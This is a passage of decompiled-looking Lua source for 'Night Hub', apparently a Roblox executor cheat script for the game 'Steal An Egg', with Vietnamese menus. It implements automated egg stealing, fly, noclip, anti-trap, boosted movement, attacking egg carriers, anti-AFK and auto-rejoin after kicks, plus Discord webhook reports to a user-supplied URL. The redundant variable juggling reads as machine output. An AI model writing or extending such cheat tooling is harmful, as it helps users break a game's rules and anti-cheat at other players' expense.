	local ok, result = pcall(HttpService.JSONDecode, HttpService, v)

	if ok then
		local v2 = result

		if type(v2) == "table" and type(v2.items) == "table" then
			tbl22.BroadcastSeq = tonumber(v2.seq) or tbl22.BroadcastSeq
			local v3 = tbl22.Seen()
			local n = #v2.items + 0 - -1
			local n2 = 1
			local n3 = -1

			while true do
				local v4 = n

				if not (n + n3 >= n2) then
					break
				end

				local n5 = n + n3
				local v5 = v2.items[v4 + n3]
				local flag = type(v5) == "table"
				local str, v6, v7, v8, v9

				if flag then
					local v10 = tostring
					local id = v5.id
					local v11, str2, v12, v13, v14, v15

					if id then
						local v16 = n5
						local v17 = n2
						local v18 = n3

						v11 = v10
						str2 = id
						v12 = v16
						v13 = v17
						v14 = v18
					else
						local v16 = n5
						local v17 = n2
						local v18 = n3

						v11 = v10
						str2 = ""
						v12 = v16
						v13 = v17
						v14 = v18
					end

					str = v11(str2)
					v6 = v12
					v7 = v13
					v8 = v14
				else
					local v10 = n5
					local v11 = n2
					local v12 = n3

					str = flag
					v6 = v10
					v7 = v11
					v8 = v12
				end

				if not str then
					str = ""
				end

				if str == "" then
					n = v6
					n2 = v7
					n3 = v8
				elseif v3[str] then
					n = v6
					n2 = v7
					n3 = v8
				else
					v3[str] = os.time()
					pcall(writefile, tbl22.SeenFile, HttpService:JSONEncode(v3))
					local notify = tbl2.Notify
					local v10 = tostring
					local title = v5.title
					local v11, v12, str2, v13, v14, v15, v16

					if title then
						local v17 = v6
						local v18 = v7
						local v19 = v8

						v11 = notify
						v12 = v10
						str2 = title
						v13 = v17
						v14 = v18
						v15 = v19
					else
						local v17 = v6
						local v18 = v7
						local v19 = v8

						v11 = notify
						v12 = v10
						str2 = "Night Hub"
						v13 = v17
						v14 = v18
						v15 = v19
					end

					local v17 = v12(str2)
					local v18 = tostring
					local content = v5.content
					local v19, v20, str3, v21, v22, v23, v24

					if content then
						local v25 = v13
						local v26 = v14
						local v27 = v15

						v19 = v17
						v20 = v18
						str3 = content
						v21 = v25
						v22 = v26
						v23 = v27
					else
						v19 = v17
						v20 = v18
						local v25 = v13
						str3 = ""
						local v26 = v25
						local v27 = v14
						v21 = v26
						local v28 = v27
						local v29 = v15
						v22 = v28
						local v30 = v29

						v23 = v30
					end

					v11(v19, v20(str3), "megaphone", "Indigo")
					task.wait(9)
					n = v21
					n2 = v22
					n3 = v23
				end
			end

			return
		end
	end

	return task.wait(3)
end

tbl22.Kicked = function(arg)
	if arg == "" then
		return
	end

	if tbl22.KickedAt then
		return
	end
	tbl22.KickedAt = os.clock()
	tbl2.Log("ERROR", "Bị ngắt: " .. arg)
	tbl22.Report("kick", arg)
	local jobId = game.JobId
	local str = os.date("%Y-%m-%d %H:%M:%S")
		.. "  job "
		.. jobId
		.. "  uptime "
		.. math.floor(time())
		.. "s  "
		.. arg
		.. "\n"

	if not pcall(appendfile, "Night Hub V2/Steal An Egg/kick-log.txt", str) then
		pcall(writefile, "Night Hub V2/Steal An Egg/kick-log.txt", str)
	end

	if tbl.AutoRejoin then
		task.spawn(function()
			local n = 6
			local n2 = 1

			local n4 = 0 + n2
			local n5 = 0 + n2

			while true do
				local wait = task.wait
				local flag = n5 == 1
				local v, n6, v2, v3, v4, v5

				if flag then
					local v6 = n4
					local v7 = n
					local v8 = n2

					v = wait
					n6 = 3
					v2 = v6
					v3 = v7
					v4 = v8
				else
					local v6 = n4
					local v7 = n
					local v8 = n2

					v = wait
					n6 = flag
					v2 = v6
					v3 = v7
					v4 = v8
				end

				n6 = n6 or 10
				v(n6)
				tbl22.Queue()
				pcall(TeleportService.Teleport, TeleportService, game.PlaceId, Players.LocalPlayer)
				local v6 = v2
				n = v3
				n2 = v4

				local v7 = v6

				if v6 + n2 <= n then
					n4 = v6 + n2
					n5 = v7 + n2
					continue
				end

				break
			end
		end)

		return
	end
end

tbl22.PromptText = function(arg)
	local str = ""

	for _, descendant in ipairs(arg:GetDescendants()) do
		if descendant:IsA("TextLabel") and #descendant.Text > #str then
			str = descendant.Text
		end
	end

	return str
end

tbl22.WatchKick = function()
	local GuiService = game:GetService("GuiService")

	tbl2.Connect(GuiService.ErrorMessageChanged, function()
		task.wait(0.3)
		tbl22.Kicked(tostring(GuiService:GetErrorMessage() or ""))
	end)

	local ok, result = pcall(function()
		return game:GetService("CoreGui"):WaitForChild("RobloxPromptGui", 10):WaitForChild("promptOverlay", 10)
	end)

	if ok then
		local v = result

		if not v then
			return
		end

		tbl2.Connect(v.ChildAdded, function(arg)
			if arg.Name == "ErrorPrompt" then
				task.wait(0.5)
				tbl22.Kicked(tbl22.PromptText(arg))
				return
			end
		end)

		return
	end
end

tbl22.Teleporting = function(arg)
	if arg == Enum.TeleportState.Started then
		tbl22.Queue()
		tbl22.Report("hop", tbl22.LastHop or "Game tự chuyển server")
		local v = os.date("%Y-%m-%d %H:%M:%S")
		local jobId = game.JobId
		local n = math.floor(time())
		local v2 = tostring
		local lastHop = tbl22.LastHop
		local v3, v4, v5, v6, str

		if lastHop then
			v3 = v
			v4 = jobId
			v5 = n
			v6 = v2
			str = lastHop
		else
			v3 = v
			v4 = jobId
			v5 = n
			v6 = v2
			str = "game tự chuyển"
		end

		local str2 = v3
			.. "  job "
			.. v4
			.. "  uptime "
			.. v5
			.. "s  hop: "
			.. v6(str)
			.. "  antiAfk="
			.. tostring(tbl.AntiAfk)
			.. "\n"

		if not pcall(appendfile, "Night Hub V2/Steal An Egg/kick-log.txt", str2) then
			pcall(writefile, "Night Hub V2/Steal An Egg/kick-log.txt", str2)
		end

		tbl22.LastHop = nil
		return
	end
end

tbl22.InfoText = function()
	return "Người chơi: "
		.. #Players:GetPlayers()
		.. "/"
		.. Players.MaxPlayers
		.. "\nPing: "
		.. math.floor(tbl6.Ping() * 1000)
		.. " ms · FPS: "
		.. (tbl21.Fps or 0)
		.. "\nJobId: "
		.. string.sub(game.JobId, 1, 13)
		.. "…"
end

tbl23.Outbox = {}
tbl23.Spotted = {}

tbl23.Valid = function()
	return tostring(tbl.WebhookUrl or ""):match("^https://%a*%.?discord%a*%.com/api/webhooks/%d+/[%w_%-]+") ~= nil
end

tbl23.Color = function(arg)
	local color

	if arg then
		color = tbl20.Tint(arg) or Color3.new(0.48627451062202454, 0.36078432202339172, 1)
	else
		color = Color3.new(0.48627451062202454, 0.36078432202339172, 1)
		return math.floor(color.R * 255) * 65536 + math.floor(color.G * 255) * 256 + math.floor(color.B * 255)
	end

	return math.floor(color.R * 255) * 65536 + math.floor(color.G * 255) * 256 + math.floor(color.B * 255)
end

tbl23.Push = function(arg, arg2, arg3)
	if #tbl23.Outbox >= 20 then
		return
	end
	local insert = table.insert
	local outbox = tbl23.Outbox
	local tbl41 = {}
	local content

	if tbl.WebhookPing then
		content = "@everyone"
	else
		content = nil
	end

	tbl41.content = content

	tbl41.embeds = {
		{
			title = tbl25.Locale.Text(arg),
			description = tbl25.Locale.Text(table.concat(arg2, "\n")),
			color = tbl23.Color(arg3),
			footer = { text = "Night Hub · Steal An Egg · " .. Players.LocalPlayer.Name },
			timestamp = DateTime.now():ToIsoDate(),
		},
	}

	insert(outbox, tbl41)
end

tbl23.Sender = function()
	local tbl41

	if type(syn) == "table" then
		tbl41 = syn or {}
	else
		tbl41 = {}
	end

	local tbl42

	if type(http) == "table" then
		tbl42 = http or {}
	else
		tbl42 = {}
	end

	local tbl43

	if type(fluxus) == "table" then
		tbl43 = fluxus or {}
	else
		tbl43 = {}
	end

	local v = request
	local request_

	if v then
		request_ = v
	else
		local v2 = http_request

		if v2 then
			request_ = v2
		else
			local request_2 = tbl41.request

			if request_2 then
				request_ = request_2
			else
				request_ = tbl42.request or tbl43.request
			end
		end
	end

	if type(request_) == "function" then
		request_ = request_ or nil
	else
		request_ = nil
		return request_
	end

	return request_
end

tbl23.Flush = function()
	if os.clock() - (tbl23.Sending or -math.huge) < 30 then
		return
	end
	local v = tbl23.Sender()

	if v and tbl23.Valid() then
		local v2 = table.remove(tbl23.Outbox, 1)
		if not v2 then
			return
		end
		tbl23.Sending = os.clock()

		task.spawn(function()
			local ok, result = pcall(v, {
				Url = tbl.WebhookUrl,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = HttpService:JSONEncode(v2),
			})

			local v3, v4, n

			if ok then
				v3 = ok
				v4 = result

				if type(v4) == "table" then
					n = tonumber(v4.StatusCode) or 0
				else
					n = 0
				end
			else
				v3 = ok
				v4 = result
				n = 0
			end

			tbl23.Sending = nil

			if n >= 200 and n < 300 then
				return
			end

			if n == 429 and #tbl23.Outbox < 20 then
				table.insert(tbl23.Outbox, 1, v2)
				tbl2.Timers.ChoreWebhookOutbox = os.clock() + 3
				return
			end

			local log = tbl2.Log
			local v5 = tostring
			local v6, v7, v8

			if v3 then
				local v9 = v5
				v6 = n
				local v10 = log
				v7 = v9
				v8 = v10
				v4 = v6
			else
				local v9 = v5
				v6 = n
				local v10 = log
				v7 = v9
				v8 = v10
			end

			v8("WARN", "Webhook lỗi " .. v7(v4))

			if tbl2.Every("WebhookFail", 30) then
				local v9 = v3
				local v10 = v6
				local notify = tbl2.Notify
				local v11 = tostring
				local v12, v13, str

				if v9 then
					local v14 = v10
					v12 = notify
					v13 = v11
					str = v14
				else
					v12 = notify
					v13 = v11
					str = "lỗi"
				end

				v12("Webhook", "Gửi thất bại (" .. v13(str) .. ")", "activity", "Red")
			end
		end)

		return
	end

	table.clear(tbl23.Outbox)
end

tbl23.Test = function()
	if tbl23.Valid() then
		if tbl23.Sender() then
			tbl23.Push("Night Hub đã kết nối", { "Webhook hoạt động.", tbl21.StatsText() })
			tbl23.Flush()
			tbl2.Notify("Webhook", "Đang gửi tin thử", "activity", "Green")
			return
		end

		tbl2.Notify("Webhook", "Executor không hỗ trợ gửi webhook", "activity", "Red")
		return
	end

	tbl2.Notify("Webhook", "Link webhook không hợp lệ", "activity", "Red")
end

tbl23.Diagnostic = function()
	if tbl.WebhookErrors then
		if not tbl23.Valid() then
			return
		end

		local v = table.remove(tbl2.Diagnostics, 1)

		if not v then
			return
		end

		local str = "?"
		local push, tbl41, str2, str3, str4, str5

		if type(identifyexecutor) == "function" then
			local ok, result = pcall(identifyexecutor)

			if ok then
				str = tostring(result) or "?"
			else
				str = "?"
				push = tbl23.Push
				tbl41 = {}
				str2 = "**Scope:** `" .. v.Scope .. "`"
				str3 = "**Phase:** `" .. v.Phase .. "` · **Job:** `" .. v.Job .. "`"
				str4 = "**Executor:** `" .. str .. "` · **Place version:** `" .. tostring(game.PlaceVersion) .. "`"
				str5 = "```\n" .. string.sub(v.Trace, 1, 1500) .. "\n```"
				tbl41[1] = str2
				tbl41[2] = str3
				tbl41[3] = str4
				tbl41[4] = str5
				push("Night Hub V4 diagnostic", tbl41)
				return
			end
		end

		push = tbl23.Push
		tbl41 = {}
		str2 = "**Scope:** `" .. v.Scope .. "`"
		str3 = "**Phase:** `" .. v.Phase .. "` · **Job:** `" .. v.Job .. "`"
		str4 = "**Executor:** `" .. str .. "` · **Place version:** `" .. tostring(game.PlaceVersion) .. "`"
		str5 = "```\n" .. string.sub(v.Trace, 1, 1500) .. "\n```"
		tbl41[1] = str2
		tbl41[2] = str3
		tbl41[3] = str4
		tbl41[4] = str5
		push("Night Hub V4 diagnostic", tbl41)
		return
	end
end

tbl23.Delivered = function(arg, arg2)
	if tbl.WebhookOn then
		local tbl41

		if type(arg) == "table" then
			tbl41 = arg or {}
		else
			tbl41 = {}
		end

		local tbl42

		if type(arg2) == "table" then
			tbl42 = arg2 or {}
		else
			tbl42 = {}
		end

		local str = tostring(tbl42.Category or tbl41.AssetCategory or tbl41.Category or tbl41.DisplayName or "?")
		local str2 = tostring(tbl42.Rarity or tbl41.Rarity or tbl4.RarityOf(str))
		if tbl4.Rank(str2) < tbl4.Rank(tbl.WebhookRarity) then
			return
		end
		local num = tonumber(tbl42.Rate)
		local v, v2, v3

		if num then
			v = str
			v2 = str2
			v3 = num
		else
			local v4 = tbl41
			v = str
			v2 = str2
			local v5 = v4
			local rate = tbl4.Rate
			local v6 = tonumber
			local assetScale = v5.AssetScale
			local v7, v8, v9

			if assetScale then
				local v10 = v5
				v7 = rate
				v8 = v6
				v9 = v10
			else
				local v10 = v6
				v9 = v5
				local v11 = rate
				v8 = v10
				v7 = v11
				assetScale = v9.Scale
			end

			local mutations = v9.Mutations
			v3 = v7(v, v8(assetScale), mutations)
		end

		local push = tbl23.Push
		local tbl43 = {}
		local str3 = "**" .. v .. "** [" .. v2 .. "]"
		local str4 = "Thu nhập: $" .. tbl4.Format(v3) .. "/s"
		local delivered = tbl2.Stats.Delivered
		local v4, v5, v6, v7, v8, n

		if delivered then
			v4 = v2
			v5 = push
			v6 = tbl43
			v7 = str3
			v8 = str4
			n = delivered
		else
			v4 = v2
			v5 = push
			v6 = tbl43
			v7 = str3
			v8 = str4
			n = 0
		end

		v6[1] = v7
		v6[2] = v8
		v6[3] = "Đã giao phiên này: " .. n
		v5("Đã giao trứng", v6, v4)
		return
	end
end

tbl23.Spawned = function(arg, arg2)
	if arg.State ~= "Slot" then
		return nil
	end

	if tbl23.Spotted[arg.Uid] then
		return nil
	end

	if (tonumber(arg.Rank) or 0) < arg2 then
		return nil
	end
	tbl23.Spotted[arg.Uid] = true
	tbl23.SpottedCount = (tbl23.SpottedCount or 0) + 1
	return arg.Rarity
end

tbl23.Spawns = function()
	local n = math.max(tbl4.Rank(tbl.WebhookSpawnRarity), 1)
	local spottedCount = tbl23.SpottedCount

	if spottedCount and spottedCount > 2000 then
		table.clear(tbl23.Spotted)
		tbl23.SpottedCount = 0
	end

	local v, v2, v3 = ipairs(tbl20.Records())
	local n2 = 0

	for _, v6 in v, v2, v3 do
		local flag = n2 < 5 and tbl23.Spawned(v6, n)

		if flag then
			local n5 = n2 + 1
			local push = tbl23.Push
			local tbl41 = {}
			local str = "**" .. tostring(v6.Category) .. "** [" .. flag .. "]"
			local v7 = tostring
			local area = v6.Area
			local v8, v9, str2, v10, v11, v12, v13

			if area then
				v8 = str
				v9 = v7
				str2 = area
			else
				v8 = str
				v9 = v7

				str2 = "?"
			end

			local str3 = "Khu: " .. v9(str2)
			local format = tbl4.Format
			local num = tonumber(v6.Rate)
			local v14, v15, n6, v16, v17, v18, v19

			if num then
				v14 = str3
				v15 = format
				n6 = num
			else
				v14 = str3
				v15 = format
				n6 = 0
			end

			local str4 = "Thu nhập: $" .. v15(n6) .. "/s"
			tbl41[1] = v8
			tbl41[2] = v14
			tbl41[3] = str4
			push("Trứng hiếm xuất hiện", tbl41, flag)
			n2 = n5
		end
	end
end

tbl23.Summary = function()
	tbl23.Push("Tổng kết " .. tbl.WebhookMinutes .. " phút", { tbl21.StatsText() })
end

tbl2.Timers.WebhookSummary = os.clock()

table.insert(tbl2.SwapNeeds, function()
	return tbl.Fly == true
end)

table.insert(tbl2.Jobs, {
	Name = "Teleport",
	Priority = 120,
	Ready = function()
		return tbl21.Goal ~= nil
	end,
	Run = tbl21.Travel,
})

table.insert(tbl2.Chores, {
	Name = "AntiAfk",
	Interval = 8,
	Ready = function()
		return tbl.AntiAfk
	end,
	Run = tbl21.AntiAfk,
})

table.insert(tbl2.Chores, {
	Name = "HideRefresh",
	Interval = 5,
	Ready = function()
		return tbl.HidePets
	end,
	Run = tbl21.ShadePets,
})

table.insert(tbl2.Chores, {
	Name = "WebhookDiagnostics",
	Interval = 2,
	Ready = function()
		return tbl.WebhookErrors and tbl23.Valid() and #tbl2.Diagnostics > 0
	end,
	Run = function()
		tbl23.Diagnostic()
		tbl23.Flush()
	end,
})

table.insert(tbl2.Chores, {
	Name = "WebhookOutbox",
	Interval = 2,
	Ready = function()
		return #tbl23.Outbox > 0
	end,
	Run = tbl23.Flush,
})

table.insert(tbl2.Chores, {
	Name = "WebhookSpawns",
	Interval = 10,
	Ready = function()
		return tbl.WebhookOn and tbl.WebhookSpawns
	end,
	Run = tbl23.Spawns,
})

table.insert(tbl2.Chores, {
	Name = "WebhookSummary",
	Interval = 30,
	Ready = function()
		return tbl.WebhookOn and tbl.WebhookSummary and tbl2.Every("WebhookSummary", tbl.WebhookMinutes * 60)
	end,
	Run = tbl23.Summary,
})

table.insert(tbl2.Chores, {
	Name = "ServerInfo",
	Interval = 2,
	Ready = function()
		return tbl22.Info ~= nil
	end,
	Run = function()
		tbl22.Info.SetDesc(tbl22.InfoText())
	end,
})

tbl21.Start = function()
	if tbl21.Started then
		return
	end
	tbl21.Started = true
	tbl2.Loop(0.2, tbl20.Step)
	tbl2.Loop(0.1, tbl21.Tune)
	tbl2.Loop(0.25, tbl21.Fly)
	tbl2.Loop(0.25, tbl21.Noclip)
	tbl2.Loop(0.1, tbl21.AntiHit)
	tbl2.Loop(0.2, tbl21.AutoHit)
	tbl2.Loop(1, tbl21.Overlay)
	tbl2.Connect(UserInputService.JumpRequest, tbl21.Jump)
	tbl2.Connect(Players.PlayerAdded, tbl21.Track)
	tbl2.Connect(Players.LocalPlayer.OnTeleport, tbl22.Teleporting)
	tbl2.Connect(TeleportService.TeleportInitFailed, tbl22.Failed)

	for _, player in ipairs(Players:GetPlayers()) do
		tbl21.Track(player)
	end

	task.spawn(tbl22.WatchKick)
	tbl22.Queue()
end

tbl25.After.WalkSpeedOn = function(arg)
	local v = tbl6.Humanoid()
	if arg then
		return
	end

	if v then
		if not tbl21.BaseSpeed then
			return
		end

		v.WalkSpeed = tbl21.BaseSpeed
		return
	end
end

tbl25.After.JumpPowerOn = function(arg)
	if arg then
		return
	end
	tbl21.Unjump()
end

tbl25.After.AntiRagdoll = function(arg)
	local v = tbl6.Humanoid()
	if arg then
		return
	end

	if v then
		v:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
		v:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
		return
	end
end

tbl25.After.Optimizer = function(arg)
	if arg then
		tbl21.Optimize()
	elseif tbl21.Optimized then
		tbl2.Notify("Tối ưu", "Vào lại server để hoàn tác", "gauge", "Orange")
	end
end

tbl25.After.HidePets = function()
	tbl21.ShadePets(true)
end

tbl25.After.HideOthers = tbl21.ShadeOthers

tbl25.After.NoRender = function(arg)
	pcall(function()
		RunService:Set3dRenderingEnabled(not arg)
	end)
end

tbl25.After.FpsCapOn = tbl21.Cap
tbl25.After.FpsCap = tbl21.Cap

tbl25.After.AntiAfk = function(arg)
	if arg then
		tbl21.AntiAfk()
		return
	end
end

tbl.ModeSteal = false
tbl.ModeFarm = false
tbl.ModeEvents = false
tbl.ModeHalloween = false

tbl25.Modes = {
	ModeSteal = { "AutoSteal", "FastStealV2", "Regrab", "RecoverDropped", "AntiTrap", "StopWhenFull" },
	ModeFarm = {
		"AutoPlace",
		"AutoHatch",
		"AutoSellPets",
		"AutoSellEggs",
		"AutoEquipBest",
		"AutoCollect",
		"AutoIndex",
		"AutoBase",
		"AutoTreadmillTier",
		"AutoTrail",
		"AutoBossMastery",
	},
	ModeEvents = { "AutoEvents" },
	ModeHalloween = { "AutoHalloweenStack" },
}

tbl25.ModeOn = function(arg)
	for _, v in ipairs(tbl25.Modes[arg]) do
		if tbl[v] == true then
			continue
		end
		return false
	end

	return true
end

tbl25.SetMode = function(arg, arg2)
	local v, v2, v3 = ipairs(tbl25.Modes[arg])

	for _, v6 in v, v2, v3 do
		local v7 = tbl25.Elements[v6]

		if v7 then
			local v11 = v7

			if tbl[v6] ~= arg2 then
				v11.Set(arg2)
			end
		end
	end
end

tbl25.StopAll = function()
	for k in pairs(tbl25.Modes) do
		tbl25.SetMode(k, false)

		if tbl25.Elements[k] then
			tbl25.Elements[k].Set(false)
		end
	end

	local v, v2, v3 = pairs(tbl2.JobKeys or {})

	for k in v, v2, v3 do
		local v6 = tbl25.Elements[k]

		if v6 then
			local v10 = v6

			if tbl[k] == true then
				v10.Set(false)
			end
		end
	end

	tbl21.Goal = nil
	tbl7.Cancel()
end

tbl25.HomePage = function(arg)
	tbl2.StatusText = tbl25.Paragraph(arg, "Đang làm", "Đang tải...", "radar", "Blue")
	tbl2.StatsText = tbl25.Paragraph(arg, "Hiệu quả", "-", "activity", "Green")

	for k in pairs(tbl25.Modes) do
		tbl[k] = tbl25.ModeOn(k)

		tbl25.After[k] = function(arg2)
			tbl25.SetMode(k, arg2 == true)
		end
	end

	tbl25.Section(arg, "Chế độ")
	tbl25.Toggle(arg, "ModeSteal", "Cướp trứng", "Tự lấy trứng ngon và mang về", "download", "Orange")
	tbl25.Toggle(arg, "ModeFarm", "Farm tiền", "Đặt, ấp, bán, nâng cấp, nhận thưởng", "coins", "Green")
	tbl25.Toggle(arg, "ModeEvents", "Sự kiện", "Tự làm sự kiện đang mở", "sparkles", "Pink")
	tbl25.Toggle(arg, "ModeHalloween", "Halloween", "Farm mọi hoạt động Halloween", "moon-star", "Orange")
	tbl25.Button(arg, "Dừng tất cả", tbl25.StopAll, "Dừng", "Tắt mọi chế độ", "square", "Red")
	local v = tbl2
	local paragraph = tbl25.Paragraph
	local v2, v3, str

	if tbl17.Summary then
		v2 = v
		v3 = paragraph
		str = tbl17.Summary() or "-"
	else
		v2 = v
		v3 = paragraph
		str = "-"
		v2.EventText = v3(arg, "Sự kiện đang mở", str, "calendar", "Purple")
		return
	end

	v2.EventText = v3(arg, "Sự kiện đang mở", str, "calendar", "Purple")
end

tbl25.StealPage = function(arg)
	tbl11.Toggle = tbl25.Toggle(
		arg,
		"AutoSteal",
		"Tự động cướp trứng",
		"Lấy trứng tốt nhất và mang về",
		"zap",
		"Orange"
	)
	tbl25.Dropdown(
		arg,
		"StealPriority",
		"Ưu tiên",
		tbl11.Priorities,
		false,
		"Tiền/s · Độ hiếm · Gần nhất · Lời mỗi chuyến",
		"target",
		"Yellow"
	)
	tbl25.Input(
		arg,
		"StealMinRate",
		"Tiền/s tối thiểu",
		"VD: 2.5M",
		"Bỏ trứng kiếm ít hơn",
		"coins",
		"Yellow"
	)
	tbl25.Divider(arg, "Lọc")
	tbl25.Dropdown(arg, "StealAreas", "Khu", tbl11.Zones, true, "Để trống = mọi khu", "map", "Green")
	local dropdown = tbl25.Dropdown
	local rarityNames = tbl4.RarityNames
	local v, tbl41

	if rarityNames then
		v = dropdown
		tbl41 = rarityNames
	else
		v = dropdown
		tbl41 = {}
	end

	v(arg, "StealRarities", "Độ hiếm", tbl41, true, "Để trống = mọi độ hiếm", "gem", "Purple")
	local dropdown2 = tbl25.Dropdown
	local speciesNames = tbl4.SpeciesNames
	local v2, tbl42

	if speciesNames then
		v2 = dropdown2
		tbl42 = speciesNames
	else
		v2 = dropdown2
		tbl42 = {}
	end

	v2(arg, "StealSpecies", "Loài", tbl42, true, "Để trống = mọi loài", "paw-print", "Brown")
	tbl11.MutationDrop = tbl25.Dropdown(
		arg,
		"StealMutations",
		"Đột biến",
		tbl10.MutationNames,
		true,
		"Để trống = mọi trứng · None = không đột biến",
		"sparkle",
		"Pink"
	)
	tbl25.Toggle(
		arg,
		"StealMissingIndex",
		"Ưu tiên loài mới",
		"Lấy trước loài chưa có trong sổ",
		"scroll",
		"Indigo"
	)
	tbl25.Divider(arg, "Mang về")
	tbl25.Toggle(arg, "HopHome", "Về nhanh", nil, "navigation", "Blue")
	tbl25.Toggle(arg, "FastStealV2", "Lấy trứng nhanh V2", "Nhanh nhất, giao được mọi khu", "zap", "Purple")
	tbl25.Toggle(
		arg,
		"FastStealV3",
		"Lấy trứng nhanh V3",
		"Thử nghiệm: nhanh hơn V2 nhiều",
		"rocket",
		"Purple"
	)
	tbl25.Slider(
		arg,
		"HopStride",
		"Độ nhanh V3 lúc đi",
		100,
		650,
		50,
		"Cao = nhanh hơn, quá cao thì bị kéo về",
		"gauge",
		"Purple"
	)
	tbl25.Slider(
		arg,
		"CarryStride",
		"Độ nhanh V3 lúc mang",
		100,
		650,
		50,
		"Hạ xuống nếu hay mất trứng khu xa",
		"gauge",
		"Purple"
	)
	tbl25.Slider(arg, "CarryBoost", "Tốc độ khi mang", 1, 1.3, 0.05, "Dùng khi tắt Về nhanh", "gauge", "Teal")
	tbl25.Toggle(arg, "Regrab", "Nhặt lại khi rơi", nil, "rotate-ccw", "Blue")
	tbl25.Toggle(
		arg,
		"RecoverDropped",
		"Nhặt trứng rơi gần",
		"Ưu tiên trứng người khác làm rơi",
		"sparkles",
		"Yellow"
	)
	tbl25.Divider(arg, "An toàn")
	tbl25.Toggle(arg, "SafeTargets", "Né khu lính nhanh", "Bỏ khu mà lính đuổi kịp bạn", "shield", "Green")
	tbl25.Toggle(
		arg,
		"SkipContested",
		"Né trứng bị tranh",
		"Bỏ trứng người khác sắp lấy",
		"users",
		"Teal"
	)
	tbl25.Toggle(arg, "AntiTrap", "Chống bẫy", "Bẫy không giữ được bạn", "shield-alert", "Red")
	tbl25.Toggle(arg, "StopWhenFull", "Dừng khi túi đầy", "Đủ 115 trứng thì ngừng", "package", "Gray")
	tbl25.Divider(arg, "Thêm")
	tbl25.Toggle(
		arg,
		"EggCamp",
		"Chờ ở tổ trứng",
		"Hết trứng thì chờ trứng mới",
		"map-pin",
		"Indigo"
	)
	tbl25.Toggle(
		arg,
		"BatHunt",
		"Săn người mang trứng",
		"Đánh người mang trứng ngon hơn",
		"swords",
		"Red"
	)
	tbl25.Divider(arg, "Máy chạy")
	tbl25.Toggle(
		arg,
		"IdleTreadmill",
		"Chạy máy khi rảnh",
		"Hết trứng thì lên máy chạy",
		"footprints",
		"Green"
	)
	tbl25.Toggle(arg, "StayTreadmill", "Luôn ở máy chạy", "Chạy máy mỗi khi rảnh", "footprints", "Teal")
	tbl25.Button(arg, "Lên máy chạy", tbl12.On, "Lên", nil, "play", "Green")
	tbl25.Button(arg, "Xuống máy chạy", tbl12.Off, "Xuống", nil, "square", "Gray")
	tbl25.Divider(arg, "Trực tiếp")
	tbl11.BestView = tbl25.Paragraph(arg, "Trứng tốt nhất", "Đang đọc bản đồ...", "trophy", "Yellow")
	tbl11.StatsView = tbl25.Paragraph(arg, "Thống kê", "Đã giao 0 · Mất 0", "activity", "Green")
	tbl11.IssueView = tbl25.Paragraph(arg, "Lỗi gần đây", "Chưa có lỗi", "alert-triangle", "Red")

	tbl25.Button(arg, "Bỏ chặn trứng", function()
		table.clear(tbl11.Blocked)
		table.clear(tbl11.Fails)
		table.clear(tbl11.Issues)
		tbl11.LastIssue = ""
		tbl11.PickAt = nil
	end, "Xoá", "Thử lại trứng đã bỏ qua", "trash-2", "Gray")

	tbl25.Button(arg, "Copy lỗi gần nhất", function()
		if setclipboard then
			local v3 = setclipboard
			local str

			if tbl11.LastIssue == "" then
				str = "Chưa có lỗi"
			else
				str = tbl11.LastIssue

				if not str then
					str = "Chưa có lỗi"
					v3(str)
					return
				end
			end

			v3(str)
			return
		end
	end, "Copy", nil, "copy", "Gray")
end

tbl25.FarmPage = function(arg)
	local v = tbl14.RarityList()
	tbl25.Section(arg, "Đặt & ấp")
	tbl13.Ui.Paragraph = tbl25.Paragraph(arg, "Nhà", tbl13.Note, "house", "Teal")
	tbl13.Ui.Place = tbl25.Toggle(
		arg,
		"AutoPlace",
		"Tự đặt trứng",
		"Đặt trứng tốt nhất khi còn chỗ",
		"house",
		"Green"
	)
	tbl25.Dropdown(arg, "PlacePriority", "Ưu tiên đặt", { "Money/s", "Rarity" }, false, nil, "target", "Green")
	tbl25.Dropdown(
		arg,
		"PlaceRarities",
		"Độ hiếm được đặt",
		v,
		true,
		"Để trống = mọi độ hiếm",
		"gem",
		"Green"
	)
	tbl25.Input(
		arg,
		"PlaceMinValue",
		"Tiền/s tối thiểu",
		"VD 2.5M",
		"Bỏ trứng kiếm ít hơn",
		"coins",
		"Green"
	)
	tbl25.Slider(
		arg,
		"PlaceAfterSteals",
		"Đặt sau N lần",
		0,
		20,
		1,
		"Số lần cướp · 0 = đặt ngay",
		"hourglass",
		"Green"
	)
	tbl13.Ui.Hatch =
		tbl25.Toggle(arg, "AutoHatch", "Tự nở trứng", "Nở trứng đã chín trên nhà", "sparkles", "Yellow")
	tbl25.Dropdown(
		arg,
		"HatchMinRarity",
		"Nở từ độ hiếm",
		v,
		false,
		"Thấp hơn thì để yên",
		"gem",
		"Yellow"
	)
	tbl25.Section(arg, "Đột biến")
	tbl25.Toggle(
		arg,
		"AutoMutation",
		"Tự dùng thuốc",
		"Dùng lên trứng giá trị nhất",
		"flask-conical",
		"Purple"
	)
	tbl25.Dropdown(
		arg,
		"MutationPick",
		"Loại thuốc",
		{ "Nitro", "Boss", "Scrambled" },
		false,
		nil,
		"flask-conical",
		"Purple"
	)
	tbl25.Section(arg, "Thú cưng")
	tbl25.Toggle(
		arg,
		"AutoEquipBest",
		"Mặc thú tốt nhất",
		"Luôn mang đội kiếm nhiều nhất",
		"shirt",
		"Blue"
	)
	tbl25.Divider(arg, "Yêu thích")
	tbl25.Toggle(arg, "AutoFavorite", "Tự thích thú", "Khóa thú quý khỏi bán và ghép", "heart", "Pink")
	tbl25.Dropdown(arg, "FavoriteMinRarity", "Thích từ độ hiếm", v, false, nil, "gem", "Pink")
	tbl25.Toggle(arg, "FavoriteMutated", "Thích thú đột biến", nil, "sparkle", "Pink")
	local dropdown = tbl25.Dropdown
	local speciesNames = tbl4.SpeciesNames
	local v2, tbl41

	if speciesNames then
		v2 = dropdown
		tbl41 = speciesNames
	else
		v2 = dropdown
		tbl41 = {}
	end

	v2(arg, "FavoriteSpecies", "Thích các loài", tbl41, true, nil, "paw-print", "Pink")
	tbl25.Divider(arg, "Ghép")
	tbl14.Ui.Fuse = tbl25.Paragraph(arg, "Ghép thú", tbl14.FuseNote, "combine", "Orange")
	tbl25.Toggle(
		arg,
		"AutoFuse",
		"Tự ghép thú",
		"Bỏ qua thú yêu thích, đang mặc, đột biến, Halloween",
		"combine",
		"Orange"
	)
